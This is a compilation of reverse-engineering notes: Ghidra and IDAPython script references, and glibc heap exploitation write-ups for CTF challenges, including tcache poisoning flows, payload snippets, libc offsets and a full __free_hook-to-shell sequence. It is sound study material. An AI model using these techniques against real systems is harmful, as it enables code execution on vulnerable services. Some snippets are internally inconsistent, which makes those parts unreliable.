        if (result.getDecompiledFunction() != null) {
            println(result.getDecompiledFunction().getC());
        }
        decomp.dispose();
    }
}
```

## ADRP+ADD 手动搜索（当 Ghidra XREF 失效时）

```python
import struct

def find_adrp_add_ref(data, target_addr, text_start, text_end):
    """Find ADRP+ADD instructions that load target_addr"""
    page = target_addr & ~0xfff
    page_offset = target_addr & 0xfff
    results = []
    for addr in range(text_start, text_end, 4):
        insn = struct.unpack_from('<I', data, addr)[0]
        # ADRP: 1xx10000
        if (insn & 0x9f000000) == 0x90000000:
            rd = insn & 0x1f
            immhi = (insn >> 5) & 0x7ffff
            immlo = (insn >> 29) & 0x3
            imm = (immhi << 2) | immlo
            if imm & 0x100000:
                imm -= 0x200000
            adrp_page = (addr & ~0xfff) + (imm << 12)
            if adrp_page == page:
                next_insn = struct.unpack_from('<I', data, addr+4)[0]
                if (next_insn & 0xffc00000) == 0x91000000:  # ADD imm12
                    add_rn = (next_insn >> 5) & 0x1f
                    add_imm = (next_insn >> 10) & 0xfff
                    if add_rn == rd and add_imm == page_offset:
                        results.append(addr)
    return results
```

## 性能数据

| 文件大小 | 分析时间 | 内存占用 |
|----------|----------|----------|
| 11 MB ARM64 ELF | ~305 秒 | ~1 GB |
| 1 MB ELF | ~30 秒 | ~300 MB |

<!-- from ghidra-python-reference.md -->
# Ghidra Python 脚本速查

> 适用于 Ghidra 12.x headless 模式和 Ghidra GUI 内置脚本管理器

## Headless 模式

```bash
# 基本用法
analyzeHeadless /tmp/projects MyProject -import target.bin -postScript script.py

# 带参数
analyzeHeadless /tmp/projects MyProject -import target.bin -postScript script.py arg1 arg2

# 指定脚本路径
analyzeHeadless /tmp/projects MyProject -import target.bin \
  -postScript ExportFunctions.java \
  -scriptPath /path/to/scripts

# 批量分析多个文件
for f in *.bin; do
  analyzeHeadless /tmp/projects "$f" -import "$f" -postScript DecompileAll.java -deleteProject
done
```

## GhidraScript API (Java)

### 获取当前程序信息

```java
Program prog = currentProgram;
String name = prog.getName();
Address entry = prog.getSymbolTable().getEntryPoint();
Language lang = prog.getLanguage();
CompilerSpec spec = prog.getCompilerSpec();
```

### 遍历函数

```java
FunctionManager fm = currentProgram.getFunctionManager();
for (Function f : fm.getFunctions(true)) {
    String name = f.getName();
    Address addr = f.getEntryPoint();
    int size = (int) f.getBody().getNumAddresses();
    boolean external = f.isExternal();
    boolean thunk = f.isThunk();
}
```

### 获取反编译结果

```java
DecompInterface decomp = new DecompInterface();
decomp.openProgram(currentProgram);
DecompiledResults res = decomp.decompileFunction(func, 10, monitor);
if (res.decompileCompleted()) {
    String c_code = res.getDecompiledFunction().getC();
    ClangNode root = res.getCCodeMarkup();
}
decomp.dispose();
```

### 字符串搜索

```java
Listing listing = currentProgram.getListing();
for (Data data : listing.getDefinedData(true)) {
    if (data.hasStringValue()) {
        String val = data.getDefaultValueRepresentation();
        Address addr = data.getAddress();
    }
}
```

### 交叉引用

```java
ReferenceManager rm = currentProgram.getReferenceManager();
Reference[] refs = rm.getReferencesTo(addr);
for (Reference ref : refs) {
    Address from = ref.getFrom();
    Function f = getFunctionContaining(from);
}
```

### 内存读写

```java
Memory mem = currentProgram.getMemory();
byte[] buf = new byte[16];
mem.getBytes(addr, buf);
mem.setByte(addr, (byte) 0x90);  // NOP
mem.setInt(addr, 0x1400001234);  // Write 4 bytes
```

### Patch 操作

```java
// NOP fill
for (int i = 0; i < len; i++) {
    setByte(addr.add(i), (byte) 0x90);
}

// 写入指令
setInt(addr, 0x1400001234);  // b 0x1234
```

## Jython (Ghidra GUI 内置 Python)

```python
# 获取当前程序
prog = currentProgram
fm = prog.getFunctionManager()

# 遍历函数
for func in fm.getFunctions(True):
    print(hex(func.getEntryPoint().getOffset()), func.getName())

# 获取反编译
from ghidra.app.decompiler import DecompInterface
decomp = DecompInterface()
decomp.openProgram(prog)
res = decomp.decompileFunction(func, 10, monitor)
print(res.getDecompiledFunction().getC())

# 内存读取
mem = prog.getMemory()
buf = mem.getBytes(addr, 16)

# Patch
mem.setByte(addr, 0x90)
```

## 常用脚本模板

### 导出函数列表 (CSV)

```java
PrintWriter pw = new PrintWriter(new FileWriter("functions.csv"));
pw.println("address,name,size,external");
for (Function f : currentProgram.getFunctionManager().getFunctions(true)) {
    pw.printf("0x%x,%s,%d,%s%n",
        f.getEntryPoint().getOffset(),
        f.getName(),
        f.getBody().getNumAddresses(),
        f.isExternal());
}
pw.close();
```

### 批量反编译

```java
DecompInterface decomp = new DecompInterface();
decomp.openProgram(currentProgram);
for (Function f : fm.getFunctions(true)) {
    DecompiledResults res = decomp.decompileFunction(f, 10, monitor);
    if (res.decompileCompleted()) {
        // res.getDecompiledFunction().getC()
    }
}
decomp.dispose();
```

### 字符串 + XREF 导出

```java
PrintWriter pw = new PrintWriter(new FileWriter("strings.csv"));
pw.println("string_addr,string,xref_from,function");
for (Data data : currentProgram.getListing().getDefinedData(true)) {
    if (data.hasStringValue()) {
        for (Reference ref : getReferencesTo(data.getAddress())) {
            Function f = getFunctionContaining(ref.getFrom());
            pw.printf("0x%x,%s,0x%x,%s%n",
                data.getAddress().getOffset(),
                data.getDefaultValueRepresentation(),
                ref.getFrom().getOffset(),
                f != null ? f.getName() : "");
        }
    }
}
pw.close();
```

<!-- from glibc-2.35-heap-exploitation.md -->
# glibc 2.35 Heap Exploitation Patterns

## Tcache Safe-Linking (glibc 2.32+)

### Encoding Formula
```
PROTECT_PTR(pos, ptr) = ptr ^ (pos >> 12)
REVEAL_PTR(ptr) = PROTECT_PTR(&ptr, ptr) = ptr ^ (&ptr >> 12)
```

- `pos` = address where the pointer is stored (chunk data start + 0x00 for `next`, +0x08 for `key`)
- `pos >> 12` = heap page number (since chunks are within a single page typically)

### Decoding a Leaked fd
- `fd_stored = next_entry ^ (chunk_page)` (for first entry in bin, next=NULL)
- `heap_page = fd_stored` (when next=NULL)
- Full heap address: `heap_base = heap_page << 12`

### Tcache Entry Structure
```c
typedef struct tcache_entry {
    struct tcache_entry *next;       // offset 0x00, safe-linked
    struct tcache_perthread_struct *key;  // offset 0x08, NOT encoded
} tcache_entry;
```

### Key Mechanism
- `key` = address of `tcache_perthread_struct` (heap_base + 0x10)
- Double-free check: `if (e->key == tcache)` → abort
- **CRITICAL**: Some builds have `key = 0` (disabled), allowing double-free through application-level checks

### Detecting key=0
After freeing and reallocating from tcache:
- Send exactly 15 'A' bytes → if strcspn returns 15 (all 'A'), bytes 8-14 are non-null → key ≠ 0
- Send exactly 16 'A' bytes → if output is much longer (passes through to old data), bytes 8-15 are 0 → key = 0

## Single-Buffer Heap Exploitation

When only one global pointer exists (must free before reallocating):

### Heap Page Leak via tcache fd
1. Allocate big chunk, fill with non-null data + '\n' at end
2. Free → tcache, fd_encoded = heap_page
3. Reallocate from tcache
4. Send single 'A' byte → overwrites fd byte 0
5. Show → 'A' + fd_bytes[1:5] (4 bytes of heap page, losing byte 0)

### Recovering byte 0 via Encoded Pointer Leak
If you can leak `encoded(A) = A ^ page` after a size confusion:
```
A = heap_base + 0x2A0  (first small chunk data)
encoded_byte0 = A_byte0 ^ page_byte0 = 0xA0 ^ page_byte0
→ page_byte0 = encoded_byte0 ^ 0xA0
```

### Size Confusion Technique
Goal: move a chunk between tcache bins to achieve count=2 in one bin.

1. Allocate A(small, 0x50), B(big, 0x90) adjacent
2. Free B → tcache[0x90], Free A → tcache[0x50]
3. Reallocate A from tcache[0x50]
4. Overflow from A into B: set `B.size = 0x51` (fake small)
5. Free A, Allocate big → gets B from tcache[0x90]
6. **Write fake next chunk header** at B+0x50 (so glibc's next-chunk check passes):
   ```python
   payload = b'Y' * 0x40 + p64(0) + p64(0x91)  # fake prev_size + size
   ```
7. Free B → B.size=0x51 → goes to tcache[0x50] (not [0x90]!)
8. Now tcache[0x50] has both A and B (count=2)

### Critical: Fake Next Chunk Header
When freeing with corrupted size, glibc checks the "next chunk" at `chunk + corrupted_size`. You MUST write valid metadata there or free() crashes:
```c
// glibc checks during free():
nextsize = chunksize(nextchunk);
if (nextsize < MINSIZE) malloc_printerr(...);  // MINSIZE=0x20
if (!prev_inuse(nextchunk)) malloc_printerr(...);
```

### Overflow Layout (small chunk → adjacent big chunk)
```
A.data[0x00-0x3F]: A's 0x40 data bytes
A.data[0x40-0x47]: B.prev_size  ← must be non-null for strcspn pass-through
A.data[0x48-0x4F]: B.size       ← 0x91 (keep valid) or 0x51 (confusion)
A.data[0x50-0x57]: B.fd         ← tcache poison value
A.data[0x58-0x5F]: B.key        ← anything ≠ tcache_struct
```

## Targets for Code Execution (glibc 2.35)

### Removed Hooks
`__malloc_hook`, `__free_hook`, `__realloc_hook` REMOVED in glibc 2.34+. Do not target them.

### Writable Targets with Libc Pointers
| Target | Address | Contains | Writable? |
|--------|---------|----------|-----------|
| stdout pointer | PIE_base + 0x4010 | FILE* → libc | Yes (.bss) |
| stderr pointer | PIE_base + 0x4018 area | FILE* → libc | Yes (.bss) |
| GOT entries | PIE_base + 0x3F70+ | libc func ptrs | **No** (Full RELRO) |
| __exit_funcs | libc_base + 0x219A78 | exit_function_list* | Yes (libc .data) |
| environ | libc_base + 0x221200 | stack pointer | Yes (libc .data) |

### GOT Write Check
Always verify if GOT is writable before targeting:
```python
# Check RELRO segment and BIND_NOW
# Full RELRO = GOT is read-only → write to GOT = SIGSEGV
# strcspn null-terminator write ALSO crashes on read-only pages
```

### stdout Leak Approach
1. Tcache poison to stdout pointer (PIE_base + 0x4010)
2. Allocate there, send "A" (1 byte) → corrupts byte 0
3. Show → leaks bytes 1-5 of libc pointer (byte 5 = 0x7F for libc addrs)
4. Reconstruct: byte 0 is known from the offset (e.g., 0x80 for _IO_2_1_stdout_)
5. **Caveat**: stdout is corrupted after this; program output breaks

### __exit_funcs Exploitation
```python
# Exit function list layout
payload = p64(0)                # next = NULL
payload += p64(1)               # idx = 1
payload += p64(4)               # fns[0].flavor = ef_cxa
payload += p64(system_addr)     # fns[0].func
payload += p64(binsh_addr)      # fns[0].arg
```
- Set `__exit_funcs` pointer to address of this fake list
- Trigger via menu "exit" option → calls `system("/bin/sh")`

## Pitfalls

| Problem | Cause | Solution |
|---------|-------|----------|
| free() crashes after size confusion | "next chunk" at chunk+fake_size has invalid metadata | Write valid prev_size+size at that offset before freeing |
| strcspn stops at unexpected null | tcache key=0, or fd upper bytes are 0 | Use non-null fill values (0x41, 0x01, etc.) for overflow padding |
| All 256 byte0 brute-force attempts fail | Target is in read-only memory (Full RELRO GOT) | Target writable .bss or libc .data instead |
| Double-free detected | tcache key ≠ 0 | Check key bytes 8-15; if non-zero, need different approach |
| Connection dies after shutdown('send') | Program's scanf gets EOF → exit(1) | Plan exploit to complete before shutdown, or use it as final step |
| Overflow doesn't reach adjacent chunk | 1-byte gap between chunks | Use strcspn continuation (non-null metadata) or allocate differently |

## glibc 2.35 Ubuntu 22.04 Offsets (common)
```
system:        libc + 0x50d70
"/bin/sh":     libc + 0x1d8698
environ:       libc + 0x221200
_IO_2_1_stdout_: libc + 0x21A780
main_arena:    libc + 0x219B80
__exit_funcs:  libc + 0x219A78
```
> Verify against target libc; offsets vary by patch level.

<!-- from glibc-2.35-tcache-exploitation.md -->
# glibc 2.35 Tcache Exploitation Patterns

Target: Ubuntu 22.04, glibc 2.35-0ubuntu3, PIE + Full RELRO + NX + Canary

## Tcache Structure (glibc 2.35)

```c
typedef struct tcache_entry {
    struct tcache_entry *next;       // offset 0, safe-linking encoded
    struct tcache_perthread_struct *key;  // offset 8, double-free detection
} tcache_entry;  // 16 bytes, stored at start of chunk data area
```

**Key observation**: On some Ubuntu 22.04 builds, `e->key` may be **all zeros** (disabled or different mechanism). Test by leaking bytes 8-15 of a freed+reallocated chunk — if all zero, double-free detection is effectively bypassed.

## Safe-Linking (glibc 2.32+)

```c
#define PROTECT_PTR(pos, ptr)  ((typeof(ptr))(((uintptr_t)(pos) >> 12) ^ ((uintptr_t)(ptr))))
#define REVEAL_PTR(ptr)        PROTECT_PTR(&ptr, ptr)
```

- **On free**: `e->next = PROTECT_PTR(&e->next, old_head)` = `old_head ^ (&e->next >> 12)`
- **On alloc**: `decoded = REVEAL_PTR(e->next)` = `e->next ^ (&e->next >> 12)`
- For first entry in a bin: `old_head = NULL`, so stored value = `&e->next >> 12 ≈ heap_page`
- **To poison**: write `target ^ (&chunk_fd >> 12)` at the fd position

## Leak Technique: strcspn Pass-Through

When a program uses `buf[strcspn(buf, "\n")] = '\0'` after reading, and a freed chunk was reallocated from tcache:

1. **tcache metadata (16 bytes)** sits at data[0:16] after free/realloc
2. `strcspn` scans for `\n` but **stops at `\0`** (C string semantics)
3. Sending N bytes of non-null, non-newline data overwrites data[0:N], then strcspn continues through tcache metadata bytes until hitting a null

**Standard leak flow**:
```
1. alloc big, fill with 'X'*0x7f+'\n', free → tcache
2. realloc from tcache (minimal data: send 'A' * 1 byte)
3. show → 'A' + fd_encoded[1:5] (byte 0 overwritten, bytes 1-4 leaked, byte 5 = 0x00)
```

**Key limitation**: byte 0 of the encoded pointer is always overwritten. The encoded heap page is ~37 bits (5 bytes), so bytes 5-7 are always 0x00.

## Size Confusion Technique

Move a chunk between tcache bins by overflowing its size field:

```
1. alloc small A, alloc big B (adjacent: A at heap+0x290, B at heap+0x2E0)
2. free B → tcache[0x90], free A → tcache[0x50]
3. alloc small → gets A from tcache[0x50]
4. overflow from A: B.size = 0x51 (makes B look like 0x50 chunk)
5. free A → tcache[0x50]
6. alloc big → gets B from tcache[0x90] (tcache_get doesn't check size)
7. free B → glibc sees size 0x51, puts in tcache[0x50] instead of [0x90]!
```

**Result**: B is now in tcache[0x50]. tcache[0x90] has one fewer entry.

**Use case**: Drain tcache[0x90] to force unsorted bin allocation for libc leak.

## Unsorted Bin Libc Leak (Without Draining Tcache)

When tcache[0x90] can't be fully drained, use **size corruption to bypass tcache entirely**:

```
1. alloc small A, big B (adjacent)
2. overflow from A: B.size = 0x421 (> 0x410, beyond tcache max)
3. free A, free B → B.size > tcache_max → B goes to UNSORTED BIN
   B.fd = B.bk = main_arena + 96 (libc address!)
4. alloc small → A from tcache[0x50]
5. overflow from A: set B.prev_size and B.size to non-null values
   (so strcspn passes through them into B.fd)
6. show → leak B.fd bytes (libc pointer, 6 non-null bytes)
```

**Why it works**: The overflow writes non-null bytes over B's prev_size and size fields, allowing strcspn to continue through to B.fd (main_arena pointer).

## Partial Heap Leak → Full Recovery

When only bytes 1-4 of `heap_page` are leaked (byte 0 overwritten):

**Method**: Use size confusion to get a second encoded pointer leak.

After moving B to tcache[0x50] via size confusion:
- B.fd = encoded(A) = A ^ (&B.fd >> 12)
- `encoded(A)` depends on heap_page in a way that uniquely identifies byte 0
- Cross-reference with the first partial leak to compute byte 0

## Key Pitfalls

| Issue | Cause | Fix |
|-------|-------|-----|
| `strcspn` stops at byte 5 of fd_encoded | heap_page < 2^40, bytes 5-7 are 0 | Accept 4-byte partial leak, recover byte 0 via secondary leak |
| tcache key = 0 (bytes 8-15 all zero) | glibc build difference | Can't use key for heap leak; use fd_encoded only |
| Wrong tcache poison target crashes | target in read-only memory (GOT after RELRO) | Use `shutdown('send')` to make read() return 0, OR target writable libc regions |
| Can't drain tcache with single global pointer | alloc+free oscillates count 0↔1 | Use size confusion to move entries to different bins |
| Full RELRO prevents GOT overwrite | mprotect(PROT_READ) after relocation | Target writable libc regions: __exit_funcs, _IO_list_all, or stack via environ |
| big alloc (0x80) doesn't overflow | read(0x80) == chunk data size (0x80) | Only small alloc (0x40) with read(0x80) creates overflow |

## Target Selection for glibc 2.35

Since `__malloc_hook`/`__free_hook` were removed in glibc 2.34:

| Target | Address | Writable | Notes |
|--------|---------|----------|-------|
| GOT entries | PIE + offset | No (Full RELRO) | Read-only after init, use for leak only |
| __exit_funcs | libc + offset | Yes | Overwrite with system("/bin/sh") handler |
| _IO_list_all | libc + offset | Yes | FSOP attack, complex but powerful |
| Stack return addr | via environ leak | Yes | ROP chain: pop_rdi + "/bin/sh" + system |
| .bss (g_buf etc) | PIE + 0x4010 | Yes | Can overwrite g_buf pointer itself |

<!-- from heap-ctf-patterns.md -->
# Heap CTF Pwn Patterns

## Virtual Filesystem Heap Exploit (KCTF 2021 Case Study)

### Pattern: Commands touch/echo/rm/mkdir/cd/ls on a virtual FS with heap-allocated nodes

**Node structure** (typical 0xa8 bytes, allocated as 0xb0 chunk):
```
+0x00: type (DWORD) + padding    // 0=dir, 1=file
+0x08: parent pointer (QWORD)    // heap addr of parent dir node
+0x10-0x8F: children[16] (QWORD each) // NULL if leaf
+0x90: name pointer (QWORD)      // heap addr of name string (malloc 0x21 -> 0x30 chunk)
+0x98: content pointer (QWORD)   // heap addr of file content (malloc len+1, variable chunk)
+0xA0: content_size (DWORD) + padding
```

**Heap layout after init + user operations**:
```
[tcache_perthread_struct 0x2a0] [root_name 0x30] [dir1_node 0xb0] [dir1_name 0x30]
[dir2_node 0xb0] [dir2_name 0x30] [file1_node 0xb0] [file1_name 0x30]
[file1_content 0x20] [file2_node 0xb0] ...
```

### Vulnerability: rm via path frees content but not node

When `func_rm(node)` is called with `node->parent != cwd` (file removed via path from different directory):
```c
// NOT in CWD path, type == 1 (file):
if (node->content) free(node->content);  // content freed!
// Missing: unlink_node(node); free(node);  // node stays!
```

**Result**: Node still accessible via path, content pointer dangling (UAF).

### Tcache Count Corruption (glibc <= 2.28, no tcache key check)

**Problem with naive tcache poisoning**: After UAF-writing a freed chunk's fd=target, the allocation chain `chunk->target` has length 2 but tcache count reflects the original N frees. After allocating `chunk`, head=target but count=N-1... but if N=1, count=0 and you can't allocate target.

**Solution**: Use count/length mismatch!

```
1. Free N chunks of same size (via rm from outside CWD)
   tcache[0x20]: chunk_N -> ... -> chunk_1 -> NULL, count=N

2. UAF-write chunk_N's fd = target_addr (via echo to rm'd file)
   tcache[0x20]: chunk_N -> target_addr (chain shortened!), count=N (unchanged!)

3. Allocate: returns chunk_N, head=target_addr, count=N-1
   (N-1 >= 1 as long as N >= 2)

4. Allocate: returns target_addr! count=N-2
   Write controlled data (e.g., system() address) via echo to file
```

**Minimum setup**: 2 files (N=2). Free both, UAF-poison the second one's fd, allocate twice.

### Full Exploit Flow (no libc leak needed!)

```
# Setup: 2 files with small content (same chunk size)
mkdir a && cd a
touch f0 && echo 8_bytes -> f0_content (0x20 chunk)
touch f1 && echo 8_bytes -> f1_content (0x20 chunk)
cd ..

# Free both (UAF on f1)
rm a/f0   # f0_content freed -> tcache[0x20] count=1
rm a/f1   # f1_content freed -> tcache[0x20] count=2, chain: f1->f0

# Tcache poisoning via UAF
echo __free_hook_addr -> a/f1  # UAF: memcpy to freed f1_content
                               # f1->fd = __free_hook (overwritten!)
                               # chain: f1 -> __free_hook, count=2

# Drain first entry
touch drain && echo junk -> drain  # malloc(9)=f1 from tcache
                                   # head=__free_hook, count=1

# Allocate at __free_hook, write system()
touch pwn && echo system_addr -> pwn  # malloc(9)=__free_hook!
                                      # memcpy(__free_hook, system, 8)
                                      # __free_hook = system!

# Trigger shell
touch sh && echo "/bin/sh\0" -> sh
rm sh  # free(sh_content) -> __free_hook("/bin/sh") -> system("/bin/sh")
```

### Key Constraints

- **No `\x0a` or `\x0d` in addresses**: read_size_buf stops at `\n`, write_to_file truncates at `\r`. Check both `__free_hook` and `system` addresses.
- **glibc 2.27 tcache has no key field**: double-free goes undetected. Fixed in 2.29+.
- **Content must be same chunk size**: All freed content chunks go to same tcache bin.
- **Node size (0xb0) != content size (variable)**: Tcache bins are per-size. Choose content size carefully.

### Alternative: Node/Content Overlap via Same-Size Allocation

If content size = 0xa8 (chunk 0xb0, same as nodes), freed content goes to tcache[0xb0]. Creating a new file reuses the chunk as a node. Then UAF-writing to the old file corrupts the new node's fields (content pointer at +0x98, content_size at +0xA0).

**Pitfall**: Overwriting the name pointer (+0x90) with NULL breaks get_node() lookups. Either preserve the name pointer or use the tcache count corruption approach instead.

### check() Character Filter Bypass

Some binaries validate names/content with a character allowlist. Typical allowed set:
- `\n` (0x0a), `-` (0x2d), `.` (0x2e), `/0-9` (0x2f-0x39), `@A-Z` (0x40-0x5a), `_` (0x5f), `a-z` (0x61-0x7a)

Heap addresses (`0x555555XXXX`) have `0x55`='U' in bytes 2-4 but `0x00`/`0x9X` in other bytes -> fails check. Cannot leak heap addresses through name-based output (ls).

Libc addresses (`0x7fXXXXXXXX`) have `0x7f`/`0x00` -> fails check. Cannot leak through name.

### PIE .dynstr "n\0" Trick (Node Name Without Heap Address)

When doing node/content overlap, writing 0xa8 bytes overwrites ALL fields including the name pointer. If you don't know heap addresses, you can't set name to a valid pointer containing "n\0".

**Solution**: PIE `.dynstr` section contains symbol name terminators. At offset **0x0569** there's `n\0` (from `strlen\0` or similar symbol). Since `.dynstr` is in the R E LOAD segment (always mapped), this is always a valid readable address.

```python
n_str_addr = pie_base + 0x0569  # "n\0" in .dynstr
# In UAF write payload:
payload[0x90:0x98] = struct.pack('<Q', n_str_addr)  # name = "n\0"
# get_node("n") → strcmp(pie_base+0x569, "n") → match!
```

### UAF Write Size Impact on Node Fields

| Write Size | Overwrites | Name Preserved? |
|-----------|-----------|----------------|
| 0x90 bytes | type, parent, children | YES (name at 0x90 untouched) |
| 0x98 bytes | + name | NO |
| 0xA0 bytes | + content | NO |
| 0xA8 bytes | + content_size | NO (full control) |

When writing < 0x98 bytes, the original name pointer is preserved. This is useful when you don't know heap addresses but want to control other fields.

When writing 0xa8 bytes (full control), must set name to a valid address. Use the PIE .dynstr trick above.

### ASLR Considerations for Remote CTF

- **Don't brute-force libc base blindly**: Each wrong `__free_hook` write → SIGSEGV → server process dies → rate limiting/ban
- **Need a leak first**: Use unsorted bin (free large chunk > 0x408) → fd/bk = main_arena, then find a way to read it
- **If no read primitive exists**: Consider timing side channel (check() pass/fail → printable/non-printable byte detection) or PIE .dynstr address probing
- **Wait between failed attempts**: Server typically auto-restarts but may ban IPs after repeated crashes

### References

- KCTF 2021 challenge: virtual FS with PIE + Full RELRO + Canary + NX, libc 2.27-3ubuntu1
- Detailed technique reference: `uaf-tcache-count-corruption.md`

<!-- from heap-exploitation-methodology.md -->
# 堆利用方法论

> glibc 2.31-2.39 堆利用技术，覆盖 tcache、unsorted bin、fastbin

## 一、堆布局基础

### 1.1 Chunk 结构 (64-bit)
```
+0x00: prev_size    (8 bytes) - 前一个 chunk 的大小 (如果前一个空闲)
+0x08: size         (8 bytes) - 当前 chunk 大小 + flags (A|M|P)
+0x10: user_data    (N bytes) - 用户数据
```

### 1.2 关键标志位
| Bit | 名称 | 含义 |
|-----|------|------|
| 0 | PREV_INUSE | 前一个 chunk 正在使用 |
| 1 | IS_MMAPPED | chunk 由 mmap 分配 |
| 2 | NON_MAIN_ARENA | 非主 arena |

### 1.3 Bin 类型
| Bin | 大小范围 | 特点 |
|-----|---------|------|
| Fastbin | 32-128 bytes (64-bit) | LIFO，不合并 |
| Tcache | 24-1040 bytes (64-bit) | LIFO，每 bin 最多 7 个 |
| Small bin | 128-1024 bytes | FIFO |
| Large bin | > 1024 bytes | FIFO，按大小排序 |
| Unsorted bin | 任何大小 | malloc 返回后才排序 |

## 二、利用技术

### 2.1 Tcache Poisoning (glibc 2.26+)
```python
# 堆溢出覆盖 tcache->fd，指向目标地址
# malloc 返回目标地址，实现任意写
payload  = b"A" * offset
payload += p64(0) + p64(0x91)      # fake chunk header
payload += p64(target_addr)         # tcache->fd = target_addr
```

### 2.2 Tcache Key Bypass (glibc 2.29+)
```python
# glibc 2.29+ 检查 tcache key 防止 double free
# 绕过: 先 free 到 unsorted bin，再 free 到 tcache
# 1. free chunk A -> tcache
# 2. fill tcache (7 chunks)
# 3. free chunk A -> unsorted bin (bypass tcache key check)
# 4. free chunk A again -> tcache (key check passes)
```

### 2.3 Safe-Linking Bypass (glibc 2.32+)
```python
# glibc 2.32+ 对 tcache/fastbin fd 做 safe-linking
# fd_encoded = (fd >> 12) ^ &fd
# 绕过: leak heap base，计算 encode 后的 fd
def safe_link_encode(ptr, pos):
    return (ptr >> 12) ^ pos

def safe_link_decode(encoded, pos):
    return (encoded ^ (pos >> 12)) << 12
```

### 2.4 Unsorted Bin Attack
```python
# 覆盖 unsorted bin bk 指针
# 下次 malloc 时，main_arena 写入目标地址
payload  = b"A" * offset
payload += p64(0) + p64(0x91)      # fake size
payload += p64(0)                   # fd
payload += p64(target_addr - 0x10)  # bk -> target_addr
```

### 2.5 House of Force
```python
# 覆盖 top chunk size 为 -1
# 然后 malloc 调整 top chunk 到目标位置
payload  = b"A" * offset
payload += p64(0) + p64(0xffffffffffffffff)  # top chunk size = -1

# 计算 offset 到目标
target_offset = (target_addr - current_top) - 0x20
malloc(target_offset)
# 现在 top chunk 在 target_addr 附近
malloc(0x10)  # 返回 target_addr
```

### 2.6 FSOP (File Stream Oriented Programming)
```python
# 覆盖 _IO_list_all 指针
# 构造 fake FILE 结构
# 触发 _IO_flush_all_lockp (通过 malloc/print abort)
```

## 三、利用步骤模板

### 3.1 通用流程
```
1. Leak libc: unsorted bin fd/bk -> main_arena -> libc base
2. Leak heap: tcache fd -> heap base
3. Control write: tcache poisoning / fastbin dup
4. Overwrite: __free_hook / __malloc_hook / exit handlers / stdout
5. Shell: system("/bin/sh") / one_gadget
```

### 3.2 Libc Leak 技巧
```python
# 方法1: unsorted bin
# free 一个 chunk 到 unsorted bin
# 读取其 fd = main_arena+96
# libc_base = fd - 0x1ecb00  (具体偏移取决于 libc 版本)

# 方法2: stdout leak
# 覆盖 stdout 的 write_base
# 触发 printf 泄露 libc 地址
```

### 3.3 Heap Leak 技巧
```python
# 方法1: tcache fd
# free chunk A，读取其 fd
# heap_base = fd (如果 chunk 在堆起始位置)

# 方法2: large bin
# free chunk 到 large bin，读取其 fd/bk
```

## 四、One-Gadget

```bash
# 查找 one-gadget
one_gadget libc.so.6

# 常见约束
# r12 == NULL 或 rsp+0x50 == NULL 或 rax == NULL
```

## 五、调试技巧

```bash
# GDB + pwndbg
pwndbg> heap
pwndbg> bins
pwndbg> vis_heap_chunks
pwndbg> arena
pwndbg> tcache

# GDB + gef
gef> heap bins
gef> heap chunks
gef> vmmap
```

<!-- from idapython-conventions.md -->
# IDAPython 脚本编码规范

> 适用于无人值守 IDA 分析所生成的所有 IDAPython 脚本。

## 导入规则

| 规则 | 说明 | 正确 | 错误 |
|------|------|------|------|
| 禁止 `import idc` | 语义模糊 | `import ida_nalt` | `import idc` |
| 禁止 `import idaapi` | 隐藏符号来源 | `import ida_funcs` | `import idaapi` |
| 禁止 `from ida_xxx import Y` | 必须通过模块前缀引用 | `ida_kernwin.msg("hi")` | `from ida_kernwin import msg` |
| `ida_idaapi` 仅引用常量 | 如 BADADDR | `ida_idaapi.BADADDR` | `ida_idaapi.get_inf_structure()` |
| 字符串用双引号 | 所有字符串字面量 | `"hello"` | `'hello'` |

**例外**：允许 `from _base import ...` 和 `from _utils import ...`。f-string 内嵌引号可用单引号。

## 日志规范

```python
ida_kernwin.msg(f"[*] 正在执行某操作: {detail}\n")   # 进行中
ida_kernwin.msg(f"[+] 操作成功: {result}\n")          # 成功
ida_kernwin.msg(f"[!] 警告或错误: {reason}\n")         # 警告/失败
```

**要求**：
- 每个关键步骤必须有 `[*]` 日志
- 成功和失败都要有对应日志（`[+]` / `[!]`）
- 日志内容使用中文，包含足够上下文（函数名、地址、路径等）
- 无头模式下日志是唯一排查手段，尤为重要

## 代码风格

- 内部辅助函数以 `_` 前缀标记
- 禁止空 `except` 块（`except: pass`）
- 捕获异常后必须处理：抛出 / 记录完整堆栈 / 返回清晰错误
- 函数返回 `True/False` 表示成功/失败
- 新脚本必须有 docstring 头部：`"""summary: ...\ndescription: ...\nlevel: ..."""`
- headless 入口逻辑必须在模块级执行（不能放在 `if __name__ == "__main__"` 内）
  - 原因：IDA 通过 `exec(code, g)` 执行 `-S` 指定的脚本，`__name__` 被设为脚本文件名而非 `"__main__"`

<!-- from idapython-reference.md -->
# IDAPython 速查手册

> IDA Pro 9.x Python API。  
> **禁止** `idat -A -S"script.py" target`（Standard 许可证失败）。

## 启动（IDA headless）

```python

import idc
import idautils
import idaapi
import ida_funcs
import ida_bytes
import ida_name
import ida_xref
import ida_segment
# 每个 ida_* 都要 import_module 后再用
```

CLI：

```bash
```

## 基础 API

```python
# 获取当前数据库信息
print("File:", idc.get_input_file_path())
print("Entry:", hex(idc.get_inf_attr(idc.INF_MIN_EA)))
```

## 函数遍历

```python
for func_ea in idautils.Functions():
    name = idc.get_func_name(func_ea)
    func = ida_funcs.get_func(func_ea)
    size = func.size() if func else 0
    flags = idc.get_func_attr(func_ea, idc.FUNCATTR_FLAGS)
    print(f"0x{func_ea:x}  {name:40s}  size={size}")
```

## 字符串搜索

```python
# 方法1: ida_strlist
slist = ida_strlist.string_list_t()
ida_strlist.setup_string_list(slist)
for s in slist:
    addr = s.ea
    val = idc.get_strlit_contents(addr, s.length, s.strtype)
    if val and b"keyword" in val:
        print(f"0x{addr:x}  {val.decode()}")

# 方法2: 搜索特定字符串
import ida_search
ea = ida_search.find_text(0, 0, 0, "password", ida_search.SEARCH_DOWN)
while ea != idc.BADADDR:
    print(f"Found at 0x{ea:x}")
    ea = ida_search.find_text(ea, 1, 0, "password", ida_search.SEARCH_DOWN)
```

## 交叉引用 (XREF)

```python
# 获取所有引用到 addr 的位置
for xref in idautils.XrefsTo(addr):
    from_addr = xref.frm
    func = ida_funcs.get_func(from_addr)
    func_name = idc.get_func_name(func.start_ea) if func else "unknown"
    print(f"  <- 0x{from_addr:x} ({func_name})")

# 获取从 addr 出发的引用
for xref in idautils.XrefsFrom(addr):
    print(f"  -> 0x{xref.to:x}")
```

## 内存读写

```python
# 读取字节
byte_val = ida_bytes.get_byte(addr)
word_val = ida_bytes.get_dword(addr)
